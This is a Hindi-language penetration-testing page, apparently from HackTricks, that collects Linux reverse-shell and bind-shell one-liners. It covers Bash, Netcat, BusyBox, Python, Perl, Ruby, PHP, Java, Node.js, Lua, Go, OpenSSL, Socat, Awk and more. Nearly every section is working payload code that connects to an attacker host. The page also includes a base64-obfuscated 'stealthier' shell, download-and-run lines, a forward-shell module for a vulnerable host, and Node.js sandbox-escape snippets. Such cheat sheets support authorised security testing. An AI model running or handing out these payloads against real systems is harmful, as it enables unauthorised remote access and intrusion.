# <span class="translation-source-anchor" id="shells---linux"></span>शेल - Linux

{{#include ../../banners/hacktricks-training.md}}

**अगर आपको इनमें से किसी भी शेल के बारे में कोई सवाल है, तो आप उन्हें** [**https://explainshell.com/**](https://explainshell.com/) से देख सकते हैं।<sup>[[9]](#references)</sup>

## <span class="translation-source-anchor" id="full-tty"></span>पूर्ण TTY

**रिवर्स शेल मिलने के बाद**[ **पूर्ण TTY प्राप्त करने के लिए यह पेज पढ़ें**](full-ttys.md)**।**

नीचे संकलित बेसलाइन रिवर्स-शेल पेलोड, HighOn.Coffee और PayloadsAllTheThings की चीट शीट में भी प्रलेखित हैं; किसी एक को चुनने से पहले लक्ष्य सिस्टम पर इंटरप्रेटर और यूटिलिटी की उपलब्धता जाँच लें।<sup>[[1]](#references)[[4]](#references)</sup>

## Bash | sh

```bash
curl https://reverse-shell.sh/1.1.1.1:3000 | bash
bash -i >& /dev/tcp/<ATTACKER-IP>/<PORT> 0>&1
bash -i >& /dev/udp/127.0.0.1/4242 0>&1 #UDP
0<&196;exec 196<>/dev/tcp/<ATTACKER-IP>/<PORT>; sh <&196 >&196 2>&196
exec 5<>/dev/tcp/<ATTACKER-IP>/<PORT>; while read line 0<&5; do $line 2>&5 >&5; done

#Short and bypass (credits to Dikline)
(sh)0>/dev/tcp/10.10.10.10/9091
#after getting the previous shell to get the output to execute
exec >&0
```

दूसरे शेल भी जाँचना न भूलें: sh, ash, bsh, csh, ksh, zsh, pdksh, tcsh और bash।

### <span class="translation-source-anchor" id="symbol-safe-shell"></span>सिंबल-सुरक्षित शेल

```bash
#If you need a more stable connection do:
bash -c 'bash -i >& /dev/tcp/<ATTACKER-IP>/<PORT> 0>&1'

#Stealthier method
#B64 encode the shell like: echo "bash -c 'bash -i >& /dev/tcp/10.8.4.185/4444 0>&1'" | base64 -w0
echo bm9odXAgYmFzaCAtYyAnYmFzaCAtaSA+JiAvZGV2L3RjcC8xMC44LjQuMTg1LzQ0NDQgMD4mMScK | base64 -d | bash 2>/dev/null
```

#### <span class="translation-source-anchor" id="shell-explanation"></span>शेल की व्याख्या

निम्नलिखित बिंदु Bash के प्रलेखित इंटरैक्टिव और रिडायरेक्शन व्यवहार का सार प्रस्तुत करते हैं:<sup>[[10]](#references)[[11]](#references)</sup>

1. **`bash -i`**: कमांड का यह हिस्सा एक इंटरैक्टिव (`-i`) Bash शेल शुरू करता है।
2. **`>&`**: कमांड का यह हिस्सा **मानक आउटपुट** (`stdout`) और **मानक त्रुटि** (`stderr`) को **एक ही गंतव्य** पर रिडायरेक्ट करने का संक्षिप्त तरीका है।
3. **`/dev/tcp/<ATTACKER-IP>/<PORT>`**: यह एक विशेष फ़ाइल है जो **निर्दिष्ट IP पते और पोर्ट से TCP कनेक्शन दर्शाती है**।
   - **आउटपुट और त्रुटि स्ट्रीम को इस फ़ाइल पर रिडायरेक्ट** करके, कमांड प्रभावी रूप से इंटरैक्टिव शेल सत्र का आउटपुट हमलावर की मशीन पर भेजता है।
4. **`0>&1`**: कमांड का यह हिस्सा **मानक इनपुट (`stdin`) को मानक आउटपुट (`stdout`) वाले ही गंतव्य पर रिडायरेक्ट करता है**।

### <span class="translation-source-anchor" id="create-in-file-and-execute"></span>फ़ाइल में बनाएँ और निष्पादित करें

```bash
echo -e '#!/bin/bash\nbash -i >& /dev/tcp/1<ATTACKER-IP>/<PORT> 0>&1' > /tmp/sh.sh; bash /tmp/sh.sh;
wget http://<IP attacker>/shell.sh -P /tmp; chmod +x /tmp/shell.sh; /tmp/shell.sh
```

## <span class="translation-source-anchor" id="forward-shell"></span>फ़ॉरवर्ड शेल

जब RCE उपलब्ध हो, लेकिन फ़ायरवॉल, NAT या आउटबाउंड फ़िल्टरिंग के कारण रिवर्स शेल अवरुद्ध हो, तो RCE चैनल पर फ़ॉरवर्ड शेल एक अर्ध-इंटरैक्टिव सत्र प्रदान कर सकता है।<sup>[[12]](#references)</sup>

इस उद्देश्य के लिए सुझाया गया टूल [toboggan](https://github.com/n3rada/toboggan.git) है, जो कमांड-निष्पादन प्रिमिटिव को एक इंटरैक्टिव सत्र में लपेटता है।<sup>[[12]](#references)</sup>

toboggan का उपयोग करने के लिए, अपने लक्ष्य सिस्टम के RCE संदर्भ के अनुरूप एक Python मॉड्यूल बनाएँ; इसके मॉड्यूल इंटरफ़ेस में `execute(command, timeout)` फ़ंक्शन अपेक्षित है, जो कमांड का आउटपुट लौटाता है।<sup>[[12]](#references)</sup> उदाहरण के लिए, `nix.py` नामक मॉड्यूल की संरचना इस प्रकार हो सकती है:

```python3
import jwt
import httpx

def execute(command: str, timeout: float = None) -> str:
    # Generate JWT Token embedding the command, using space-to-${IFS} substitution for command execution
    token = jwt.encode(
        {"cmd": command.replace(" ", "${IFS}")}, "!rLsQaHs#*&L7%F24zEUnWZ8AeMu7^", algorithm="HS256"
    )

    response = httpx.get(
        url="https://vulnerable.io:3200",
        headers={"Authorization": f"Bearer {token}"},
        timeout=timeout,
        # ||BURP||
        verify=False,
    )

    # Check if the request was successful
    response.raise_for_status()

    return response.text
```

toboggan के मौजूदा कमांड-लाइन फ़ॉर्म का उपयोग करके मॉड्यूल चलाएँ:<sup>[[12]](#references)</sup>

```shell
toboggan nix.py
```

इससे इंटरैक्टिव सत्र शुरू होता है। अंतर्निहित Burp Suite बैकएंड के लिए `toboggan --request burp_request.xml` का उपयोग करें; कमांड-रैपर बैकएंड के लिए `toboggan --exec-wrapper '<command_template>'` का उपयोग करें।<sup>[[12]](#references)</sup>

एक अन्य विकल्प `IppSec` का फ़ॉरवर्ड-शेल कार्यान्वयन [**https://github.com/IppSec/forward-shell**](https://github.com/IppSec/forward-shell) है।<sup>[[13]](#references)</sup>

आपको निम्नलिखित हिस्सों में बदलाव करने होंगे:<sup>[[13]](#references)</sup>

- कमज़ोर होस्ट का URL
- आपके पेलोड का प्रीफ़िक्स और सफ़िक्स (यदि कोई हो)
- पेलोड भेजने का तरीका (हेडर? डेटा? अतिरिक्त जानकारी?)

फिर, आप **कमांड भेज** सकते हैं या पूरा PTY पाने के लिए **`upgrade` कमांड** का उपयोग कर सकते हैं; कार्यान्वयन लगभग 1.3 सेकंड के अंतराल पर आउटपुट की जाँच करता है।<sup>[[13]](#references)</sup>

## Netcat

```bash
nc -e /bin/sh <ATTACKER-IP> <PORT>
nc <ATTACKER-IP> <PORT> | /bin/sh #Blind
rm /tmp/f;mkfifo /tmp/f;cat /tmp/f|/bin/sh -i 2>&1|nc <ATTACKER-IP> <PORT> >/tmp/f
nc <ATTACKER-IP> <PORT1>| /bin/bash | nc <ATTACKER-IP> <PORT2>
rm -f /tmp/bkpipe;mknod /tmp/bkpipe p;/bin/sh 0</tmp/bkpipe | nc <ATTACKER-IP> <PORT> 1>/tmp/bkpipe
```

## BusyBox

BusyBox कई यूटिलिटी को एक छोटे एक्ज़िक्यूटेबल में समेटता है और छोटे या एम्बेडेड Linux सिस्टमों में आम है। यदि अलग से `nc` उपलब्ध नहीं है, तो देखें कि क्या BusyBox इसे उपलब्ध कराता है:<sup>[[8]](#references)[[19]](#references)</sup>

```bash
busybox --list-full | grep -E '(^|/)nc$'
busybox nc <ATTACKER-IP> <PORT> -e /bin/sh
busybox nc <ATTACKER-IP> <PORT> -e sh
```

यदि `busybox nc` मौजूद है, लेकिन इंटरैक्टिव एक्ज़िक्यूशन अस्थिर है, तो उस ऐपलेट के लिए `nc` सेक्शन में दिया गया FIFO पैटर्न अपनाएँ:<sup>[[2]](#references)[[8]](#references)</sup>

```bash
rm -f /tmp/f;mkfifo /tmp/f;cat /tmp/f|/bin/sh -i 2>&1|busybox nc <ATTACKER-IP> <PORT> >/tmp/f
```

## gsocket

[https://www.gsocket.io/deploy/](https://www.gsocket.io/deploy/) पर आधिकारिक डिप्लॉयमेंट निर्देश देखें।<sup>[[14]](#references)</sup>

```bash
bash -c "$(curl -fsSL gsocket.io/x)"
```

## <span class="translation-source-anchor" id="telnet"></span>टेलनेट

```bash
telnet <ATTACKER-IP> <PORT> | /bin/sh #Blind
rm /tmp/f;mkfifo /tmp/f;cat /tmp/f|/bin/sh -i 2>&1|telnet <ATTACKER-IP> <PORT> >/tmp/f
telnet <ATTACKER-IP> <PORT> | /bin/bash | telnet <ATTACKER-IP> <PORT>
rm -f /tmp/bkpipe;mknod /tmp/bkpipe p;/bin/sh 0</tmp/bkpipe | telnet <ATTACKER-IP> <PORT> 1>/tmp/bkpipe
```

## Whois

**हमलावर**

```bash
while true; do nc -l <port>; done
```

Whois सेक्शन में बताई गई Enter/CTRL+D इनपुट क्रम का ही उपयोग करें।<sup>[[3]](#references)</sup>

**पीड़ित**

```bash
export X=Connected; while true; do X=`eval $(whois -h <IP> -p <Port> "Output: $X")`; sleep 1; done
```

## Python

```bash
#Linux
export RHOST="127.0.0.1";export RPORT=12345;python -c 'import sys,socket,os,pty;s=socket.socket();s.connect((os.getenv("RHOST"),int(os.getenv("RPORT"))));[os.dup2(s.fileno(),fd) for fd in (0,1,2)];pty.spawn("/bin/sh")'
python -c 'import socket,subprocess,os;s=socket.socket(socket.AF_INET,socket.SOCK_STREAM);s.connect(("10.0.0.1",1234));os.dup2(s.fileno(),0); os.dup2(s.fileno(),1); os.dup2(s.fileno(),2);p=subprocess.call(["/bin/sh","-i"]);'
#IPv6
python -c 'import socket,subprocess,os,pty;s=socket.socket(socket.AF_INET6,socket.SOCK_STREAM);s.connect(("dead:beef:2::125c",4343,0,2));os.dup2(s.fileno(),0); os.dup2(s.fileno(),1); os.dup2(s.fileno(),2);p=pty.spawn("/bin/sh");'
```

## Perl

```bash
perl -e 'use Socket;$i="<ATTACKER-IP>";$p=80;socket(S,PF_INET,SOCK_STREAM,getprotobyname("tcp"));if(connect(S,sockaddr_in($p,inet_aton($i)))){open(STDIN,">&S");open(STDOUT,">&S");open(STDERR,">&S");exec("/bin/sh -i");};'
perl -MIO -e '$p=fork;exit,if($p);$c=new IO::Socket::INET(PeerAddr,"[IPADDR]:[PORT]");STDIN->fdopen($c,r);$~->fdopen($c,w);system$_ while<>;'
```

## Ruby

```bash
ruby -rsocket -e'f=TCPSocket.open("10.0.0.1",1234).to_i;exec sprintf("/bin/sh -i <&%d >&%d 2>&%d",f,f,f)'
ruby -rsocket -e 'exit if fork;c=TCPSocket.new("[IPADDR]","[PORT]");while(cmd=c.gets);IO.popen(cmd,"r"){|io|c.print io.read}end'
```

## PHP

```php
// Using 'exec' is the most common method, but assumes that the file descriptor will be 3.
// Using this method may lead to instances where the connection reaches out to the listener and then closes.
php -r '$sock=fsockopen("10.0.0.1",1234);exec("/bin/sh -i <&3 >&3 2>&3");'

// Using 'proc_open' makes no assumptions about what the file descriptor will be.
// See https://security.stackexchange.com/a/198944 for more information
<?php $sock=fsockopen("10.0.0.1",1234);$proc=proc_open("/bin/sh -i",array(0=>$sock, 1=>$sock, 2=>$sock), $pipes); ?>

<?php exec("/bin/bash -c 'bash -i >/dev/tcp/10.10.14.8/4444 0>&1'"); ?>
```

## Java

```bash
r = Runtime.getRuntime()
p = r.exec(["/bin/bash","-c","exec 5<>/dev/tcp/ATTACKING-IP/80;cat <&5 | while read line; do \$line 2>&5 >&5; done"] as String[])
p.waitFor()
```

## Ncat

```bash
victim> ncat <ip> <port,eg.443> --ssl  -c  "bash -i 2>&1"
attacker> ncat -l <port,eg.443> --ssl
```

### <span class="translation-source-anchor" id="through-an-explicit-outbound-proxy"></span>स्पष्ट आउटबाउंड प्रॉक्सी के माध्यम से

यदि टार्गेट HTTP `CONNECT` या SOCKS प्रॉक्सी तक पहुँच सकता है, लेकिन लिसनर से सीधे TCP कनेक्शन नहीं खोल सकता, तो कनेक्ट मोड में **Ncat** का उपयोग करें। प्रॉक्सी को लिसनर के होस्ट और पोर्ट तक टनल की अनुमति देनी चाहिए; `CONNECT` केवल सेटअप के बाद बाइट्स फ़ॉरवर्ड करता है, इसलिए साधारण शेल **HTTP ट्रैफ़िक नहीं** है और केवल HTTP प्रॉक्सी का उपयोग करने से एन्क्रिप्टेड नहीं हो जाता।<sup>[[20]](#references)[[21]](#references)[[22]](#references)</sup>

```bash
# Attacker: expose a listener reachable from the proxy
ncat -l 443

# Target: HTTP CONNECT proxy (default proxy type)
ncat --proxy <PROXY_HOST>:<PROXY_PORT> --proxy-type http --exec "/bin/sh -i" <ATTACKER_HOST> 443

# Target: use this instead for a SOCKS5 proxy
ncat --proxy <PROXY_HOST>:<PROXY_PORT> --proxy-type socks5 --exec "/bin/sh -i" <ATTACKER_HOST> 443
```

प्रमाणीकरण वाली प्रॉक्सी के लिए, Ncat `--proxy-auth` या `NCAT_PROXY_AUTH` स्वीकार करता है (बाद वाला विकल्प कमांड आर्ग्युमेंट में क्रेडेंशियल डालने से बचाता है)।<sup>[[23]](#references)</sup> डिफ़ॉल्ट रूप से, डेस्टिनेशन होस्टनाम प्रॉक्सी द्वारा हल किए जाते हैं; `--proxy-dns local` का उपयोग केवल तभी करें जब स्थानीय रिज़ॉल्यूशन आवश्यक हो।<sup>[[23]](#references)</sup> यदि प्रॉक्सी को `CONNECT` के अलावा TLS या एप्लिकेशन प्रोटोकॉल भी अनिवार्य करने हों, तो यह मानने के बजाय कि पोर्ट 443 किसी कच्चे शेल को छिपा देता है, उपयुक्त एन्क्रिप्टेड ट्रांसपोर्ट का उपयोग करें; WebSocket-आधारित ट्रांसपोर्ट के लिए [टनलिंग और पोर्ट फ़ॉरवर्डिंग](../tunneling-and-port-forwarding.md) देखें।<sup>[[22]](#references)[[24]](#references)</sup>

## Golang

```bash
echo 'package main;import"os/exec";import"net";func main(){c,_:=net.Dial("tcp","192.168.0.134:8080");cmd:=exec.Command("/bin/sh");cmd.Stdin=c;cmd.Stdout=c;cmd.Stderr=c;cmd.Run()}' > /tmp/t.go && go run /tmp/t.go && rm /tmp/t.go
```

## Lua

```bash
#Linux
lua -e "require('socket');require('os');t=socket.tcp();t:connect('10.0.0.1','1234');os.execute('/bin/sh -i <&3 >&3 2>&3');"
#Windows & Linux
lua5.1 -e 'local host, port = "127.0.0.1", 4444 local socket = require("socket") local tcp = socket.tcp() local io = require("io") tcp:connect(host, port); while true do local cmd, status, partial = tcp:receive() local f = io.popen(cmd, 'r') local s = f:read("*a") f:close() tcp:send(s) if status == "closed" then break end end tcp:close()'
```

## NodeJS

```javascript
(function(){
    var net = require("net"),
        cp = require("child_process"),
        sh = cp.spawn("/bin/sh", []);
    var client = new net.Socket();
    client.connect(8080, "10.17.26.64", function(){
        client.pipe(sh.stdin);
        sh.stdout.pipe(client);
        sh.stderr.pipe(client);
    });
    return /a/; // Prevents the Node.js application form crashing
})();


or

require('child_process').exec('nc -e /bin/sh [IPADDR] [PORT]')
require('child_process').exec("bash -c 'bash -i >& /dev/tcp/10.10.14.2/6767 0>&1'")

or

-var x = global.process.mainModule.require
-x('child_process').exec('nc [IPADDR] [PORT] -e /bin/bash')

or

// If you get to the constructor of a function you can define and execute another function inside a string
"".sub.constructor("console.log(global.process.mainModule.constructor._load(\"child_process\").execSync(\"id\").toString())")()
"".__proto__.constructor.constructor("console.log(global.process.mainModule.constructor._load(\"child_process\").execSync(\"id\").toString())")()


or

// Abuse this syntax to get a reverse shell
var fs = this.process.binding('fs');
var fs = process.binding('fs');

or

https://gitlab.com/0x4ndr3/blog/blob/master/JSgen/JSgen.py
```

## <span class="translation-source-anchor" id="zsh-built-in-tcp"></span>Zsh (अंतर्निर्मित TCP)

```bash
# Requires no external binaries; leverages zsh/net/tcp module
zsh -c 'zmodload zsh/net/tcp; ztcp <ATTACKER-IP> <PORT>; zsh -i <&$REPLY >&$REPLY 2>&$REPLY'
```

## Rustcat (rcat)

[https://github.com/robiot/rustcat](https://github.com/robiot/rustcat) – Rust में लिखा गया आधुनिक netcat-जैसा लिसनर।<sup>[[5]](#references)</sup>

```bash
# Attacker – interactive listener with history & tab-completion
rcat listen -ib 55600

# Victim – download a Linux release binary and connect back with /bin/bash
curl -L https://github.com/robiot/rustcat/releases/download/v3.0.0/rcat-v3.0.0-linux-x86_64 -o /tmp/rcat \
  && chmod +x /tmp/rcat \
  && /tmp/rcat connect -s /bin/bash <ATTACKER-IP> 55600
```

प्रोजेक्ट के दस्तावेज़ों में बताई गई सुविधाएँ:<sup>[[5]](#references)</sup>
- इंटरैक्टिव मोड में कमांड हिस्ट्री और टैब-कम्प्लीशन
- `-s` से `connect` द्वारा उपयोग किए जाने वाले शेल एक्ज़ीक्यूटेबल का चयन करें

## pwncat-cs

यदि आपके पास पहले से **कोई भी कच्चा रिवर्स शेल** है, लेकिन ऐसा लिसनर चाहिए जो अधिक उपयोगी सेशन सेट अप कर सके, तो `pwncat-cs` कनेक्शन संभाल सकता है और रिमोट PTY बनाने की कोशिश कर सकता है।<sup>[[7]](#references)</sup>

```bash
# Attacker - catch a plain reverse shell and auto-upgrade it when possible
python3 -m pip install --user pwncat-cs
pwncat-cs -lp 4444

# Victim - reuse any payload from this page
bash -c 'bash -i >& /dev/tcp/<ATTACKER-IP>/4444 0>&1'
```

यह **एन्क्रिप्टेड** `ssl-bind` और `ssl-connect` चैनलों का भी समर्थन करता है, इसलिए ट्रांसपोर्ट एन्क्रिप्शन की आवश्यकता होने पर आप इसे `ncat --ssl` या `socat OPENSSL:` पेलोड के साथ इस्तेमाल कर सकते हैं।<sup>[[7]](#references)</sup>

## <span class="translation-source-anchor" id="revsh-encrypted--pivot-ready"></span>revsh (एन्क्रिप्टेड और पिवट के लिए तैयार)

`revsh` एक छोटा C क्लाइंट/सर्वर है, जो **एन्क्रिप्टेड Diffie-Hellman टनल** पर पूरा TTY उपलब्ध कराता है और रिवर्स VPN-जैसे पिवटिंग के लिए वैकल्पिक रूप से **TUN/TAP** इंटरफ़ेस जोड़ सकता है।<sup>[[6]](#references)</sup>

```bash
# Build after preparing the OpenSSL dependency as described in the repository README
git clone https://github.com/emptymonkey/revsh && cd revsh && make

# Attacker – controller/listener on 443
revsh -c 0.0.0.0:443

# Victim – reverse shell over the encrypted tunnel
./revsh <ATTACKER-IP>:443
```

`revsh` के दस्तावेज़ों में बताए गए उपयोगी फ़्लैग:<sup>[[6]](#references)</sup>
- `-b`: बाइंड-शेल मोड (इसे दोनों सिरों पर सक्षम करें)
- `-D [LHOST:]LPORT` या `-B [RHOST:]RPORT`: डायनेमिक SOCKS 4/4a/5 फ़ॉरवर्डिंग
- `-x`: प्रॉक्सी का स्वचालित सेटअप बंद करें, जिसमें डिफ़ॉल्ट TUN/TAP सेटअप भी शामिल है

एन्क्रिप्टेड टनल शेल ट्रैफ़िक को प्लेनटेक्स्ट के रूप में उजागर होने से बचाती है, लेकिन यह अपने आप नेटवर्क नीति को दरकिनार नहीं करती।<sup>[[6]](#references)</sup>

## OpenSSL

यह अनुभाग प्रमाणपत्र बनाने और TLS पर शेल चलाने के लिए OpenSSL के `req`, `s_server` और `s_client` कमांड का उपयोग करता है।<sup>[[15]](#references)[[16]](#references)[[17]](#references)</sup>

हमलावर (Kali)

```bash
openssl req -x509 -newkey rsa:4096 -keyout key.pem -out cert.pem -days 365 -nodes #Generate certificate
openssl s_server -quiet -key key.pem -cert cert.pem -port <l_port>
```

पीड़ित

```bash
#Linux - one-port TLS shell using a named pipe
mkfifo /tmp/.s; /bin/sh -i </tmp/.s 2>&1 | openssl s_client -quiet -connect <ATTACKER_IP>:<PORT> >/tmp/.s; rm /tmp/.s

#If the target needs SNI / hostname validation to blend with a fronted TLS service
mkfifo /tmp/.s; /bin/sh -i </tmp/.s 2>&1 | openssl s_client -quiet -servername <DOMAIN> -verify_return_error -verify_hostname <DOMAIN> -connect <ATTACKER_IP>:<PORT> >/tmp/.s; rm /tmp/.s
```

अलग-अलग इनपुट/आउटपुट चैनल चाहिए हों, तो आप अब भी क्लासिक **दो-लिसनर** पैटर्न का उपयोग कर सकते हैं।<sup>[[16]](#references)[[17]](#references)</sup>

```bash
#Linux
openssl s_client -quiet -connect <ATTACKER_IP>:<PORT1>|/bin/bash|openssl s_client -quiet -connect <ATTACKER_IP>:<PORT2>

#Windows
openssl.exe s_client -quiet -connect <ATTACKER_IP>:<PORT1>|cmd.exe|openssl s_client -quiet -connect <ATTACKER_IP>:<PORT2>
```

## **Socat**

[https://github.com/andrew-d/static-binaries](https://github.com/andrew-d/static-binaries)

### <span class="translation-source-anchor" id="bind-shell"></span>बाइंड शेल

```bash
victim> socat TCP-LISTEN:1337,reuseaddr,fork EXEC:bash,pty,stderr,setsid,sigint,sane
attacker> socat FILE:`tty`,raw,echo=0 TCP:<victim_ip>:1337
```

### <span class="translation-source-anchor" id="reverse-shell"></span>रिवर्स शेल

```bash
attacker> socat TCP-LISTEN:1337,reuseaddr FILE:`tty`,raw,echo=0
victim> socat TCP4:<attackers_ip>:1337 EXEC:bash,pty,stderr,setsid,sigint,sane
```

## Awk

```bash
awk 'BEGIN {s = "/inet/tcp/0/<IP>/<PORT>"; while(42) { do{ printf "shell>" |& s; s |& getline c; if(c){ while ((c |& getline) > 0) print $0 |& s; close(c); } } while(c != "exit") close(s); }}' /dev/null
```

## Finger

**हमलावर**

```bash
while true; do nc -l 79; done
```

कमांड भेजने के लिए उसे लिखें, Enter दबाएँ और STDIN रोकने के लिए CTRL+D दबाएँ।<sup>[[3]](#references)</sup>

**पीड़ित**

```bash
export X=Connected; while true; do X=`eval $(finger "$X"@<IP> 2> /dev/null')`; sleep 1; done

export X=Connected; while true; do X=`eval $(finger "$X"@<IP> 2> /dev/null | grep '!'|sed 's/^!//')`; sleep 1; done
```

## Gawk

```bash
#!/usr/bin/gawk -f

BEGIN {
        Port    =       8080
        Prompt  =       "bkd> "

        Service = "/inet/tcp/" Port "/0/0"
        while (1) {
                do {
                        printf Prompt |& Service
                        Service |& getline cmd
                        if (cmd) {
                                while ((cmd |& getline) > 0)
                                        print $0 |& Service
                                close(cmd)
                        }
                } while (cmd != "exit")
                close(Service)
        }
}
```

## Xterm

यह पोर्ट 6001 पर आपके सिस्टम से कनेक्ट करने की कोशिश करेगा।<sup>[[2]](#references)</sup>

```bash
xterm -display 10.0.0.1:1
```

रिवर्स शेल को पकड़ने के लिए, नीचे दिखाए अनुसार पोर्ट 6001 पर सुनने वाला X सर्वर इस्तेमाल करें।<sup>[[2]](#references)</sup>

```bash
# Authorize host
xhost +targetip
# Listen
Xnest :1
```

## Groovy

[frohoff](https://gist.github.com/frohoff/fed1ffaab9b9beeb1c76) द्वारा। ध्यान दें: Java रिवर्स शेल Groovy के लिए भी काम करता है।<sup>[[18]](#references)</sup>

```bash
String host="localhost";
int port=8044;
String cmd="cmd.exe";
Process p=new ProcessBuilder(cmd).redirectErrorStream(true).start();Socket s=new Socket(host,port);InputStream pi=p.getInputStream(),pe=p.getErrorStream(), si=s.getInputStream();OutputStream po=p.getOutputStream(),so=s.getOutputStream();while(!s.isClosed()){while(pi.available()>0)so.write(pi.read());while(pe.available()>0)so.write(pe.read());while(si.available()>0)po.write(si.read());so.flush();po.flush();Thread.sleep(50);try {p.exitValue();break;}catch (Exception e){}};p.destroy();s.close();
```

## <span class="translation-source-anchor" id="references"></span>संदर्भ

- [1] [रिवर्स शेल चीट शीट: PHP, ASP, Netcat, Bash और Python](https://highon.coffee/blog/reverse-shell-cheat-sheet/)
- [2] [रिवर्स शेल चीट शीट](https://pentestmonkey.net/cheat-sheet/shells/reverse-shell-cheat-sheet)
- [3] [रिवर्स शेल के लिए Whois और Finger का उपयोग](https://tcm1911.github.io/posts/whois-and-finger-reverse-shell/)
- [4] [PayloadsAllTheThings - रिवर्स शेल चीटशीट](https://github.com/swisskyrepo/PayloadsAllTheThings/blob/master/Methodology%20and%20Resources/Reverse%20Shell%20Cheatsheet.md)
- [5] [rustcat - आधुनिक पोर्ट लिसनर और रिवर्स शेल](https://github.com/robiot/rustcat)
- [6] [revsh - टर्मिनल समर्थन, डेटा टनलिंग और उन्नत पिवटिंग क्षमताओं वाला रिवर्स शेल](https://github.com/emptymonkey/revsh)
- [7] [pwncat (pwncat-cs) - पोस्ट-एक्सप्लॉइटेशन प्लेटफ़ॉर्म](https://github.com/calebstewart/pwncat)
- [8] [busybox | GTFOBins](https://gtfobins.org/gtfobins/busybox/)
- [9] [explainshell.com](https://explainshell.com/)
- [10] [Bash संदर्भ पुस्तिका: रीडायरेक्शन](https://www.gnu.org/s/bash/manual/html_node/Redirections.html)
- [11] [Bash संदर्भ पुस्तिका: Bash चलाना](https://www.gnu.org/software/bash/manual/html_node/Invoking-Bash.html)
- [12] [toboggan](https://github.com/n3rada/toboggan)
- [13] [forward-shell](https://github.com/IppSec/forward-shell)
- [14] [ग्लोबल सॉकेट परिनियोजन निर्देश](https://www.gsocket.io/deploy/)
- [15] [openssl-req](https://docs.openssl.org/4.0/man1/openssl-req/)
- [16] [openssl-s_server](https://docs.openssl.org/master/man1/openssl-s_server/)
- [17] [openssl-s_client](https://docs.openssl.org/master/man1/openssl-s_client/)
- [18] [शुद्ध Groovy/Java रिवर्स शेल](https://gist.github.com/frohoff/fed1ffaab9b9beeb1c76)
- [19] [BusyBox](https://busybox.net/about.html)
- [20] [Ncat प्रॉक्सीकरण](https://nmap.org/ncat/guide/ncat-proxy.html)
- [21] [Ncat कमांड निष्पादन](https://nmap.org/ncat/guide/ncat-exec.html)
- [22] [RFC 9110: CONNECT](https://www.rfc-editor.org/rfc/rfc9110.html#section-9.3.6)
- [23] [Ncat संदर्भ मार्गदर्शिका](https://nmap.org/book/ncat-man.html)
- [24] [wstunnel README](https://github.com/erebe/wstunnel/blob/main/README.md)

{{#include ../../banners/hacktricks-training.md}}
